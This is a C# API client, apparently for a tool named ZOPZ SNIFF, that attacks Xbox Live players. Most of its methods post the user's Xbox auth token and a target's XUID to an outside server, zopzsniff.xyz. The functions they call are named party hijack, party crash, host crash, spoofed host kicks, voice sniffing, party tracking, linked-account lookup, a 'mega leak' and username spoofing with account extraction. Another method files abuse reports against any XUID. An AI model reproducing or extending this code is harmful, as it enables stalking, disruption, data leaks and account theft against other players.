using System.Net.Http;
using System.IO;
using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;
using ZOPZ_SNIFF.Json.Xbox;

namespace ZOPZ_SNIFF.Api
{
    public class XboxAPI
    {
        private readonly HttpClient _client = new HttpClient();
        private readonly string _token;

        public XboxAPI(string apikey)
        {
            _token = apikey;
            _client.DefaultRequestHeaders.Add("Authorization", _token);
        }


        public async Task<string> GetSessionInfo(string xuid)
        {
            string json = JsonSerializer.Serialize(new
            {
                global = true,
                owners = new
                {
                    xuids = new string[1]
                    {
                        xuid
                    }
                },
                type = "activity"
            });
            _client.DefaultRequestHeaders.Add("x-xbl-contract-version", "107");
            HttpResponseMessage response = await _client.PostAsync("https://sessiondirectory.xboxlive.com/handles/query?include=relatedInfo&followed=true", new StringContent(json));
            _client.DefaultRequestHeaders.Remove("x-xbl-contract-version");
            string resp = await response.Content.ReadAsStringAsync();
            File.WriteAllText("SessionInfo.json", resp);
            return resp;
        }

        public async Task<PartyData?> GetSessionInfoParsed(string xuid)
        {
            string json = JsonSerializer.Serialize(new
            {
                global = true,
                owners = new
                {
                    xuids = new string[1]
                    {
                        xuid
                    }
                },
                type = "activity"
            });
            _client.DefaultRequestHeaders.Add("x-xbl-contract-version", "107");
            HttpResponseMessage response = await _client.PostAsync("https://sessiondirectory.xboxlive.com/handles/query?include=relatedInfo&followed=true", new StringContent(json));
            _client.DefaultRequestHeaders.Remove("x-xbl-contract-version");
            string resp = await response.Content.ReadAsStringAsync();
            
            // Parse the response to get Results
            using (JsonDocument doc = JsonDocument.Parse(resp))
            {
                JsonElement root = doc.RootElement;
                if (root.TryGetProperty("results", out JsonElement results) && results.ValueKind == JsonValueKind.Array)
                {
                    // Return first result's session data if available
                    if (results.GetArrayLength() > 0)
                    {
                        var firstResult = results[0];
                        if (firstResult.TryGetProperty("sessionRef", out JsonElement sessionRef))
                        {
                            // Get session handle from sessionRef
                            if (sessionRef.TryGetProperty("name", out JsonElement sessionName))
                            {
                                string sessionHandle = sessionName.GetString() ?? string.Empty;
                                if (!string.IsNullOrEmpty(sessionHandle) && Guid.TryParse(sessionHandle, out Guid guid))
                                {
                                    return await GetGameLobbyParsed(guid);
                                }
                            }
                        }
                    }
                }
            }
            return null;
        }

        public async Task<string> GetGameLobby(Guid guid)
        {
            HttpResponseMessage response = await _client.GetAsync($"https://sessiondirectory.xboxlive.com/handles/{guid}/session?nocommit=true");
            string resp = await response.Content.ReadAsStringAsync();
            File.WriteAllText("GameLobby.json", resp);
            return resp;
        }

        public async Task<PartyData?> GetGameLobbyParsed(Guid guid)
        {
            try
            {
                _client.DefaultRequestHeaders.Add("x-xbl-contract-version", "107");
                HttpResponseMessage response = await _client.GetAsync($"https://sessiondirectory.xboxlive.com/handles/{guid}/session?nocommit=true");
                _client.DefaultRequestHeaders.Remove("x-xbl-contract-version");
                string resp = await response.Content.ReadAsStringAsync();
                File.WriteAllText("GameLobby.json", resp);
                
                if (!response.IsSuccessStatusCode)
                {
                    System.Diagnostics.Debug.WriteLine($"GetGameLobbyParsed: HTTP {response.StatusCode} - {resp}");
                    return null;
                }
                
                if (string.IsNullOrWhiteSpace(resp))
                {
                    System.Diagnostics.Debug.WriteLine("GetGameLobbyParsed: Empty response");
                    return null;
                }
                
                try
                {
                    var partyData = JsonSerializer.Deserialize<PartyData>(resp);
                    if (partyData == null)
                    {
                        System.Diagnostics.Debug.WriteLine("GetGameLobbyParsed: Deserialization returned null");
                    }
                    return partyData;
                }
                catch (Exception ex)
                {
                    System.Diagnostics.Debug.WriteLine($"GetGameLobbyParsed: Deserialization error: {ex.Message}");
                    System.Diagnostics.Debug.WriteLine($"GetGameLobbyParsed: Response content: {resp.Substring(0, Math.Min(500, resp.Length))}");
                    return null;
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"GetGameLobbyParsed: Exception: {ex.Message}");
                return null;
            }
        }

        public async Task<PartyData?> GetGameLobbyAsync(Guid guid)
        {
            return await GetGameLobbyParsed(guid);
        }


        public async Task<Root?> GetProfile()
        {
            _client.DefaultRequestHeaders.Add("x-xbl-contract-version", "2");
            HttpResponseMessage response = await _client.GetAsync("https://profile.xboxlive.com/users/me/profile/settings?settings=Gamertag");
            _client.DefaultRequestHeaders.Remove("x-xbl-contract-version");
            string raw = await response.Content.ReadAsStringAsync();
            return JsonSerializer.Deserialize<Root>(raw);
        }

        public async Task<Root?> GetProfileAsync()
        {
            return await GetProfile();
        }

        public async Task<Zopz?> PartyStatusRequest(string? userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/get", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz();
        }

        public async Task<List<Member>?> GetPartyMembers(string? userId)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userId
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/get", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                Zopz? zopz = JsonSerializer.Deserialize<Zopz>(raw);
                return zopz?.Data?.Members?.Values?.ToList();
            }
            return new List<Member>();
        }
        public async Task<Zopz?> LinkedAccountsRequest(string userID, string targetXuid)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/linked-accounts", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to fetch linked accounts" };
        }
        public async Task<Zopz?> VoiceSniffRequest(string userID, string targetXuid)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/voice-sniff", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to sniff voice metadata" };
        }

        public async Task<dynamic?> MegaLeakRequest(string userID, string targetXuid)
        {
            string json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid
            });

            HttpResponseMessage response = await _client.PostAsync(
                "https://zopzsniff.xyz/api/xbox/party/mega-leak",
                new StringContent(json, Encoding.UTF8, "application/json")
            );

            string raw = await response.Content.ReadAsStringAsync();

            if (response.IsSuccessStatusCode)
            {
                // Parse JSON dynamically
                var dynJson = JsonNode.Parse(raw);
                return dynJson;
            }

            // Return a simple dynamic object for failure
            return new
            {
                success = false,
                message = "Failed to execute mega leak"
            };
        }

        public async Task<Zopz?> SpoofUsernameAccountRequest(string userID, string targetXuid, string targetGamertag)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid,
                targetGamertag
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/spoof-username-account", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to spoof username and extract account" };
        }
        public async Task<Zopz?> Unkickable(string userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/nokick/", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz();
        }
        public async Task<Zopz?> SpoofHostKickRequest(string userID, string targetXuid)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/spoof-host-kick", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to spoof host and kick" };
        }
        public async Task<Zopz?> OpenPartyRequest(string userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/open/", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz();
        }

        public async Task<Zopz?> ClosePartyRequest(string userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/close/", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz();
        }
        public async Task<Zopz?> HijackPartyRequest(string userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/hijack", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to hijack party" };
        }
        public async Task<Zopz?> TrackPartyRequest(string userID, string targetXuid)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID,
                targetXuid
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/track", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to track party" };
        }
        public async Task<Zopz?> CrashPartyRequest(string userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/crash", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz { Success = false, Message = "Failed to crash party" };
        }
        public async Task<Zopz?> Crashpartyhost(string? userID)
        {
            string? json = JsonSerializer.Serialize(new
            {
                token = _token,
                xuid = userID
            });
            HttpResponseMessage response = await _client.PostAsync("https://zopzsniff.xyz/api/xbox/party/hostcrash/", new StringContent(json, Encoding.UTF8, "application/json"));
            if (response.IsSuccessStatusCode)
            {
                string raw = await response.Content.ReadAsStringAsync();
                return JsonSerializer.Deserialize<Zopz>(raw);
            }
            return new Zopz();
        }

        public async Task<string> SendFeedback(string? targetXuid, string? _textReason)
        {
            string? json = JsonSerializer.Serialize(new
            {
                feedbackType = "CommsVoiceMessage",
                textReason = _textReason,
                evidenceId = (string?)null,
                feedbackContext = "User"
            });
            _client.DefaultRequestHeaders.Add("x-xbl-contract-version", "101");
            HttpResponseMessage response = await _client.PostAsync($"https://reputation.xboxlive.com/users/xuid({targetXuid})/feedback", new StringContent(json, Encoding.UTF8, "application/json"));
            _client.DefaultRequestHeaders.Remove("x-xbl-contract-version");
            return response.IsSuccessStatusCode ? "Feedback sent successfully!" : $"Failed to send feedback. Status code: {response.StatusCode}";
        }
    }
}
